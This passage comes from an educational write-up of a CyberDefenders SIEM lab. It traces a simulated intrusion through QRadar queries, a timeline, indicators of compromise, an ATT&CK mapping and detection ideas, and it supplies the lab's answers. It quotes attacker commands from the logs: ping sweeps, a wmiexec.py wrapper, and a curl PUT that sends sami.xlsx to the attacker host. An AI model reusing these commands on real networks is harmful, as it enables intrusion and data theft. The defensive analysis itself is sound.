29 of 33 rows form one run from **11:06:25 PM to 11:08:10 PM**: `192.168.20.1` through `192.168.20.30`, skipping `.26` (the sensor).

**Step 2: find the command (narrow the time window)**

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       QIDNAME(qid) AS "Event Name"
FROM events
WHERE EventID='800'
  AND LOGSOURCENAME(logsourceid)='HD-FIN-03'
ORDER BY starttime ASC
START '2020-11-08 23:00' STOP '2020-11-08 23:10'
```

Two groups of events. Open one from each:

```powershell
1..30 | % {"192.168.10.$($_): $(Test-Connection -count 1 -comp 192.168.10.$($_) -quiet)"}   # 11:03:09 PM
1..30 | % {"192.168.20.$($_): $(Test-Connection -count 1 -comp 192.168.20.$($_) -quiet)"}   # 11:05:25 PM
```

The `192.168.10.0` sweep stays in the attacker's own segment; the `192.168.20.0` sweep crosses into the server network that holds the DC (`192.168.20.20`).

![Q23a](screenshots/q23a.png) ![Q23b](screenshots/q23b.png)

**Answer: `192.168.20.0`**

---

### Q24: What is the name of the employee who hired the attacker?

```sql
SELECT DATEFORMAT(starttime,'MMM d, yyyy, h:mm:ss a') AS "Start Time",
       LOGSOURCENAME(logsourceid) AS "Log Source",
       "Process CommandLine"
FROM events
WHERE EventID='1'
  AND "Process CommandLine" ILIKE '%.xlsx%'
ORDER BY starttime ASC
START '2020-11-08 00:00' STOP '2020-11-11 00:00'
```

| Time (9 Nov) | Host | Command |
|---|---|---|
| 10:30:02 | HD-FIN-02 | `curl -X PUT --upload-file sami.xlsx http://192.20.80.25:8000` |
| 10:30:44 | HD-FIN-02 | `del sami.xlsx` |
| 10:42:38 | MGNT-01 | `rm sami.xlsx` |
| 10:42:59 | MGNT-01 | `del sami.xlsx` |

With Domain Admin and shells on three machines, the attacker took exactly **one** file, then tried to delete it on two hosts. The only employee name in the attacker's commands is **Sami**.

> **Evidence caveat:** the logs prove `sami.xlsx` was uploaded and deletions were attempted. That the file concerns Sami, and that Sami engaged the attacker, are inferences that the lab asks us to draw. Real follow-up: disk images of HD-FIN-02 / MGNT-01, Office 365 message trace for `important_instructions.docx`, and interviews.

![Q24](screenshots/q24.png)

**Answer: `Sami`**

---

## Unified attack timeline

All times **UTC** (QRadar Start Time).

| Time (UTC) | Host | Event | Q |
|---|---|---|---|
| 2020-10-23 16:27:03 | perimeter | Offense 3: 1,071 firewall denies from 192.20.80.25 | Q6 |
| 2020-11-08 22:28:47 | HD-FIN-03 | Firefox resolves `sfeur.loki.delve.office.com` | Q16 |
| 22:29:08 | HD-FIN-03 | Connection to Exchange Online `40.101.92.178:443` | Q16 |
| 22:29:30 | HD-FIN-03 | Firefox saves `important_instructions.docx` | Q13 |
| 22:30:03 | HD-FIN-03 | Word opens the document | Q17 |
| 22:30:49 | HD-FIN-03 | Metasploit payload alert (SID 2025644) | Q4 |
| 22:31:02 | HD-FIN-03 | `FSETPBEUsIek.exe` starts (PID 7384) | Q17, Q19 |
| 22:35:17 | HD-FIN-03 | `cscript` runs `uCOadJlMb.vbs` | Q17 |
| 22:35:48 | HD-FIN-03 | Injection into `notepad.exe` (PID 3828) | Q8, Q19 |
| 22:39:08 | HD-FIN-03 | Search for `project48-transactions.xlsx` | Q7 |
| 22:55:07 | HD-FIN-03 | `Get-Process` check for Sysmon | Q10 |
| 23:03:09 | HD-FIN-03 | Ping sweep of 192.168.10.1-30 | Q23 |
| 23:05:25 | HD-FIN-03 | Ping sweep of 192.168.20.1-30 | Q23 |
| 23:14:10 | HD-FIN-03 | Injected Notepad opens LDAP to 192.168.20.20 | Q12 |
| 2020-11-09 09:24:40 | DC | Administrator network logon from 192.168.10.15; first `wmiexec.py` command | Q20 |
| 09:26:03 / 09:26:24 | DC | `reg query` ScriptBlockLogging / Transcription | Q10 |
| 09:27:27 | DC | Account `rambo` created | Q18 |
| 09:28:00 | DC | `rambo` added to Domain Admins | Q18 |
| 09:51:43 | DC | `rambo` network logon from 192.168.10.15 | Q18 |
| 09:51:45 | network | PowerShell/EXE over SMB to DC; second Metasploit alert | Q4, Q5 |
| 09:53:39 | DC | Run key `SsGHOMcjsj` to `PjvQTe.vbs` | Q14 |
| 10:11:24 | DC | Named-pipe echo (getsystem pattern) | Q20 |
| 10:23:23 | HD-FIN-02 | First `wmiexec.py` command | Q20 |
| 10:29:52 | network | HTTP PUT `/sami.xlsx`, 43,062 bytes, 201 Created | Q21 |
| 10:30:02 | HD-FIN-02 | `curl -X PUT --upload-file sami.xlsx ...` | Q21 |
| 10:30:44 | HD-FIN-02 | `del sami.xlsx` | Q11 |
| 10:33:15 | MGNT-01 | First `wmiexec.py` command | Q20 |
| 10:42:38 / 10:42:59 | MGNT-01 | `rm sami.xlsx` / `del sami.xlsx` | Q11 |

A silence of more than nine hours separates the two days. The attacker returns holding domain admin credentials that nothing in these logs shows being stolen.

## Indicators of compromise

**Network**

| Indicator | Context |
|---|---|
| `192.20.80.25` | Attacker server: payload delivery, call-back, exfiltration |
| TCP 449 / TCP 448, TCP 25 | Call-backs from HD-FIN-03 / from the DC |
| `http://192.20.80.25:8000/sami.xlsx` | HTTP PUT exfiltration URL |
| `curl/7.55.1` PUT to a bare IP | Exfiltration request pattern |

**Files and hashes**

| Indicator | Context |
|---|---|
| `important_instructions.docx` | Malicious document, `...\Downloads\` |
| MD5 `9D08221599FCD9D35D11F9CBD6A0DEA3` | The document |
| SHA256 `C7738E24AFDE6DE31DD2E9F8E57305EF3F04164608E6B2CDB93B1BDE0EDA3863` | The document |
| `FSETPBEUsIek.exe` (MD5 `6F37EB2B7F6720B48588FB2B84ED17C8`) | First-stage implant |
| `uCOadJlMb.vbs`, `FaFRuwJIlNvBNaT.exe` | Dropper script and rebuilt payload (HD-FIN-03) |
| `PjvQTe.vbs`, `QIaObCCH.exe` | Persistence script and rebuilt payload (DC) |
| `sami.xlsx` | Exfiltrated workbook |

**Host artifacts**

| Indicator | Context |
|---|---|
| `HKU\.DEFAULT\...\CurrentVersion\Run\SsGHOMcjsj = C:\Windows\TEMP\PjvQTe.vbs` | Run-key persistence on DC |
| `cmd.exe /Q /c <cmd> 1> \\127.0.0.1\ADMIN$\__<epoch> 2>&1` | `wmiexec.py` wrapper |
| `notepad.exe` (PID 3828) making network connections | Injected process |

**Accounts to rotate:** `rambo` (delete), `Administrator`, `nour`, `Adam`, `krbtgt` and all domain accounts.

**Not indicators (false leads):** `VMwareResolutionSet.exe` creating threads in `csrss.exe`; SID 2027865 and 2009702; the Security Onion sensor's own curl alert to 140.82.121.4; port 25 traffic from the DC (implant, not mail); the `BA06C3B7...` Zone.Identifier hash; `EXCEL.EXE /dde` on 9 Nov.

## MITRE ATT&CK mapping

| Tactic | Technique | Evidence |
|---|---|---|
| Reconnaissance | T1595.001 Scanning IP Blocks | Offense 3 (Q6) |
| Initial Access | T1566 Phishing (inferred) | Document downloaded during an Office 365 session (Q13, Q16) |
| Execution | T1204.002 Malicious File | Word opens the document, implant runs (Q17) |
| Execution | T1059.001 / .003 / .005 PowerShell, cmd, VBScript | Q7, Q14, Q17, Q20, Q23 |
| Execution | T1047 WMI | `wmiexec.py` (Q20) |
| Persistence | T1547.001 Registry Run Keys | `SsGHOMcjsj` (Q14) |
| Persistence | T1136.002 Create Domain Account | `rambo` (Q18) |
| Privilege Escalation | T1098.007 Additional Local or Domain Groups | `rambo` to Domain Admins (Q18) |
| Privilege Escalation | T1078.002 Valid Accounts: Domain | Administrator / rambo (Q18, Q20) |
| Privilege Escalation | T1134.001 Token Impersonation | Named-pipe echo (Q20) |
| Stealth | T1055 Process Injection | Implant into `notepad.exe` (Q8, Q19) |
| Stealth | T1070.004 File Deletion | `del sami.xlsx` (Q11) |
| Discovery | T1018 Remote System Discovery | ICMP sweeps, `net view` (Q15, Q23) |
| Discovery | T1083 / T1518.001 / T1012 | File search, Sysmon check, `reg query` (Q7, Q10) |
| Lateral Movement | T1021.002 SMB/Admin Shares | `ADMIN$` output redirection (Q20) |
| Collection | T1005 Data from Local System | `sami.xlsx` (Q21) |
| Command and Control | T1571 Non-Standard Port / T1105 Ingress Tool Transfer | Ports 448/449, staged payloads (Q4) |
| Exfiltration | T1048.003 Unencrypted Non-C2 Protocol | HTTP PUT with curl (Q21) |

## Detection ideas

- **wmiexec.py wrapper:** `cmd.exe` command line containing both `/Q /c` and `\\127.0.0.1\ADMIN$\__` (baseline approved admin hosts).
- **Account created then promoted:** Security 4720 followed within 10 minutes by 4728 / 4732 / 4756 for the same account.
- **Run key to script or temp path:** Sysmon 13 on `\CurrentVersion\Run\` where data ends in `.vbs`, `.js`, `.ps1` or contains `\Temp\`.
- **Injection:** Sysmon 8 excluding known sources (here only `VMwareResolutionSet.exe`).
- **Network from programs that have none:** Sysmon 3 where the image is `notepad.exe` and the port is 88, 389 or 445.
- **Repeated rejected call-backs:** many Zeek `REJ` / `S0` connections from one internal host to one external IP in an hour.
- **ICMP sweep:** one source pinging more than 20 distinct internal hosts in 5 minutes.
- **Workstation upload with curl:** `curl` with `--upload-file` / `-T`, or an HTTP PUT to a bare IP.
- **Offense memory:** a reference set of previous offense sources matched against new IDS alert sources.

## Lessons learned / traps

1. **Closed offenses are hidden by default.** Clear the filter in the Offenses tab (Q6).
2. **No time clause, no results.** Always add `START ... STOP ...`.
3. **Sysmon Source/Destination IP both name the reporting host.** Search the payload for the real destination (Q12).
4. **The `DC ` log source ends in a space** (Q20, Q22).
5. **Loud is not important.** The top IDS alert is informational (Q5); 10 of 11 injection events are VMware (Q8); the biggest connection count to the attacker is failed call-backs (Q4).
6. **Source vs target in injection events** (Q19).
7. **Event ID 15 is reused by other providers**, and a Zone.Identifier hash is not the file's hash (Q13).
8. **Sensor clock is about 2 h 51 min behind.** Use QRadar Start Time, not Zeek/Suricata `ts`.
9. **Separate proof from inference.** Email delivery (Q16), Adam as legitimate admin (Q22) and Sami's role (Q24) are inferences.


## Credits & disclaimer

- Lab created by the **CyberDefenders** team. Visit [cyberdefenders.org](https://cyberdefenders.org/) to try it yourself.
- This repository is an educational write-up. All data comes from a training lab; no real organisation or person is involved.
- Please try the lab on your own before reading the solutions.
